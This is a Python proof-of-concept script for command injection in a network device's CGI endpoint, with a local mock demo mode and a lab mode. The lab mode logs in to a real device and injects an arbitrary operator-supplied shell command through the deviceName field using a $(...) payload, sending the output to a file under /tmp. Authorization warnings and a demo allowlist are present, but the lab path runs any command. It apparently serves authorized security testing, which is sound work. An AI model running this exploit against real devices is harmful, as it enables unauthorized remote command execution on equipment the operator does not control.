#!/usr/bin/env python3
"""Demonstration-only command-injection PoC.

WARNING
-------
This script is for education and authorized lab verification only. Do not use
it against devices, networks, or accounts you do not own or have explicit
written permission to test. Lab mode accepts arbitrary commands: you are
responsible for what you run. Use only benign proof commands.

Modes
-----
demo
    Runs a local mock CGI on localhost. Only the built-in benign commands are
    allowed, and command output is printed. No real device is contacted.

lab
    Sends a command-injection request to an authorized lab device. The real
    CGI does not return command output, so output is redirected to a file on
    the device (default /tmp/p) for inspection through a serial console or
    another authorized access method. Use --no-capture for commands that
    manage their own output or background themselves.

Examples
--------
    python3 scripts/poc_cmd_injection.py --mode demo

    python3 scripts/poc_cmd_injection.py --mode lab \
      --base-url https://<lab-device> \
      --username <user> \
      --insecure \
      --i-have-authorization \
      --command "id"

    python3 scripts/poc_cmd_injection.py --mode lab \
      --base-url https://<lab-device> \
      --username <user> \
      --insecure \
      --i-have-authorization \
      --command "sleep 5" --no-capture
"""

from __future__ import annotations

import argparse
import getpass
import json
import re
import subprocess
import sys
import threading
import time
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

try:
    import requests
except ImportError:  # pragma: no cover
    print("Missing dependency: requests", file=sys.stderr)
    print("Install with: python3 -m pip install -r scripts/requirements.txt", file=sys.stderr)
    raise SystemExit(2)

WARNING = """\
======================================================================
  DEMONSTRATION ONLY — AUTHORIZED LAB USE ONLY
  Lab mode can run arbitrary commands. Use only a device you own or are
  explicitly authorized to test. Never use destructive commands, reverse
  shells, persistence, or data exfiltration. The local demo is limited to
  benign commands and does not contact a device.
======================================================================"""

DEMO_ALLOWED = ("id", "hostname", "uname", "sleep")
ENDPOINT = "/cgi-bin/cgi/req_LanStaticAddrAdd.cgi"
DEFAULT_OUTPUT = "/tmp/p"


class PoCError(RuntimeError):
    pass


def post_json(session: requests.Session, url: str, payload: dict, timeout: float, verify: bool) -> dict:
    response = session.post(url, json=payload, timeout=timeout, verify=verify)
    response.raise_for_status()
    try:
        return response.json()
    except ValueError:
        return {"raw": response.text[:500]}


def demo_payload(command: str, sleep_seconds: int) -> str:
    if command == "sleep":
        return f"x$(sleep {sleep_seconds})"
    mapping = {"uname": "uname -a", "id": "id -u", "hostname": "hostname"}
    if command not in mapping:
        raise PoCError(f"demo mode only supports: {', '.join(DEMO_ALLOWED)}")
    return f"x$({mapping[command]})"


def lab_payload(command: str, output_file: str, capture: bool) -> str:
    command = command.strip()
    if not command:
        raise PoCError("--command must not be empty")
    if capture:
        return f"x$({command} >{output_file} 2>&1)"
    return f"x$({command})"


def local_demo(command: str, sleep_seconds: int) -> int:
    payload = demo_payload(command, sleep_seconds)

    class Handler(BaseHTTPRequestHandler):
        def do_POST(self) -> None:  # noqa: N802
            if self.path != ENDPOINT:
                self.send_error(404)
                return
            length = int(self.headers.get("Content-Length", "0"))
            body = json.loads(self.rfile.read(length) or b"{}")
            name = body.get("deviceName", "")
            # Mimic the vulnerable string construction without calling the
            # real vendor helper. The demo payloads are allowlisted.
            mock_cmd = f'printf "mock reservation name: %s\\n" "{name}"'
            try:
                proc = subprocess.run(
                    mock_cmd, shell=True, capture_output=True, text=True, timeout=15
                )
                reply = {
                    "result": True,
                    "stdout": proc.stdout,
                    "stderr": proc.stderr,
                }
            except subprocess.TimeoutExpired:
                reply = {"result": False, "error": "mock command timed out"}
            raw = json.dumps(reply).encode()
            self.send_response(200)
            self.send_header("Content-Type", "application/json")
            self.send_header("Content-Length", str(len(raw)))
            self.end_headers()
            self.wfile.write(raw)

        def log_message(self, *_args) -> None:
            return

    server = ThreadingHTTPServer(("127.0.0.1", 0), Handler)
    thread = threading.Thread(target=server.serve_forever, daemon=True)
    thread.start()
    port = server.server_address[1]
    try:
        session = requests.Session()
        result = post_json(
            session,
            f"http://127.0.0.1:{port}{ENDPOINT}",
            {
                "RequestVerifyToken": "demo",
                "Static_IP": "192.0.2.10",
                "MAC": "02:00:00:00:00:01",
                "deviceName": payload,
            },
            10,
            True,
        )
    finally:
        server.shutdown()
        server.server_close()
        thread.join(timeout=2)

    print("Payload sent to local mock:", payload)
    print("Mock response:")
    print(json.dumps(result, indent=2))
    print()
    print("This demonstrates how a field value becomes shell input.")
    print("No real device, package, or network target was used.")
    return 0


def lab_login(session: requests.Session, base: str, username: str, password: str, timeout: float, verify: bool) -> str:
    token_data = post_json(
        session, f"{base}/cgi-bin/cgi/token_query.cgi", {}, timeout, verify
    )
    token = token_data.get("RequestVerifyToken")
    if not token:
        raise PoCError("did not receive a login token")

    login = post_json(
        session,
        f"{base}/cgi-bin/cgi/login_req.cgi",
        {"RequestVerifyToken": token, "usr": username, "pwd": password},
        timeout,
        verify,
    )
    if not login.get("result"):
        raise PoCError("login was rejected")

    token_data = post_json(
        session, f"{base}/cgi-bin/cgi/token_query.cgi", {}, timeout, verify
    )
    token = token_data.get("RequestVerifyToken")
    if not token:
        raise PoCError("did not receive a post-login token")
    return token


def lab_mode(args: argparse.Namespace) -> int:
    if not args.i_have_authorization:
        print(
            "Refusing: pass --i-have-authorization only for a device you own "
            "or are explicitly authorized to test.",
            file=sys.stderr,
        )
        return 2
    if not args.base_url:
        print("Refusing: --base-url is required for lab mode.", file=sys.stderr)
        return 2
    if not re.fullmatch(r"/tmp/[A-Za-z0-9._-]+", args.output_file):
        print("--output-file must be a simple path under /tmp/.", file=sys.stderr)
        return 2

    password = args.password
    if password is None:
        password = getpass.getpass("Lab device password: ")

    base = args.base_url.rstrip("/")
    session = requests.Session()
    session.headers.update({"User-Agent": "odu-cmdinj-poc/1.1 (authorized lab)"})
    if args.insecure:
        requests.packages.urllib3.disable_warnings()  # type: ignore[attr-defined]

    token = lab_login(session, base, args.username, password, args.timeout, not args.insecure)
    capture = not args.no_capture
    payload = lab_payload(args.command, args.output_file, capture)
    start = time.monotonic()
    response = post_json(
        session,
        f"{base}{ENDPOINT}",
        {
            "RequestVerifyToken": token,
            "Static_IP": args.static_ip,
            "MAC": args.mac,
            "deviceName": payload,
        },
        args.timeout,
        not args.insecure,
    )
    elapsed = time.monotonic() - start

    print(WARNING)
    print(f"Command: {args.command}")
    print(f"Payload: {payload}")
    print(f"HTTP result: {json.dumps(response, indent=2)}")
    print(f"Elapsed: {elapsed:.2f}s")

    sleep_match = re.fullmatch(r"sleep\s+(\d{1,2})", args.command.strip())
    if sleep_match:
        requested = int(sleep_match.group(1))
        if elapsed >= max(1.0, requested * 0.5):
            print("Timing indicates the injected sleep command ran.")
        else:
            print("No clear timing delay. The endpoint may be patched, stubbed, or rejected.")
    elif capture:
        print("The CGI does not return command output.")
        print(f"Output was redirected to {args.output_file} on the device.")
        print("Read it through an authorized console:")
        print(f"  cat {args.output_file}")
        print(f"  rm -f {args.output_file}")
    else:
        print("No capture requested. Check the device for the command's effect.")
        print("Use this mode only for commands that manage their own output.")

    return 0


def main() -> int:
    parser = argparse.ArgumentParser(
        description="Demonstration-only command-injection PoC for authorized lab use.",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog=WARNING,
    )
    parser.add_argument("--mode", choices=("demo", "lab"), default="demo")
    parser.add_argument(
        "--command",
        default=None,
        help='command to run; demo defaults to "id", lab defaults to "id" (examples: "id", "cat /etc/version", "sleep 5")',
    )
    parser.add_argument(
        "--sleep-seconds",
        type=int,
        default=5,
        help="seconds for the demo sleep command (1-30)",
    )
    parser.add_argument("--base-url", help="lab device URL, for example https://<lab-device>")
    parser.add_argument("--username", default="admin", help="lab login username")
    parser.add_argument("--password", help="lab password; prompted if omitted")
    parser.add_argument("--insecure", action="store_true",
                        help="do not verify the lab device TLS certificate")
    parser.add_argument("--static-ip", default="192.0.2.10",
                        help="RFC 5737 documentation address for the lab reservation")
    parser.add_argument("--mac", default="02:00:00:00:00:01",
                        help="locally administered MAC for the lab reservation")
    parser.add_argument("--output-file", default=DEFAULT_OUTPUT,
                        help="file on the device for command output (default: /tmp/p)")
    parser.add_argument("--no-capture", action="store_true",
                        help="do not redirect output; use for commands that manage their own output")
    parser.add_argument("--timeout", type=float, default=20.0)
    parser.add_argument("--i-have-authorization", action="store_true",
                        help="required for lab mode; confirms written authorization")
    args = parser.parse_args()

    print(WARNING)
    if args.mode == "demo":
        command = args.command or "id"
        if command not in DEMO_ALLOWED:
            print(
                f"Demo mode only supports: {', '.join(DEMO_ALLOWED)}. "
                "Use --mode lab with authorization for another command.",
                file=sys.stderr,
            )
            return 2
        if command == "sleep" and not (1 <= args.sleep_seconds <= 30):
            print("sleep-seconds must be between 1 and 30.", file=sys.stderr)
            return 2
        return local_demo(command, args.sleep_seconds)

    if args.command is None:
        args.command = "id"
    try:
        return lab_mode(args)
    except (PoCError, requests.RequestException) as exc:
        print(f"Lab request failed: {exc}", file=sys.stderr)
        return 1


if __name__ == "__main__":
    raise SystemExit(main())
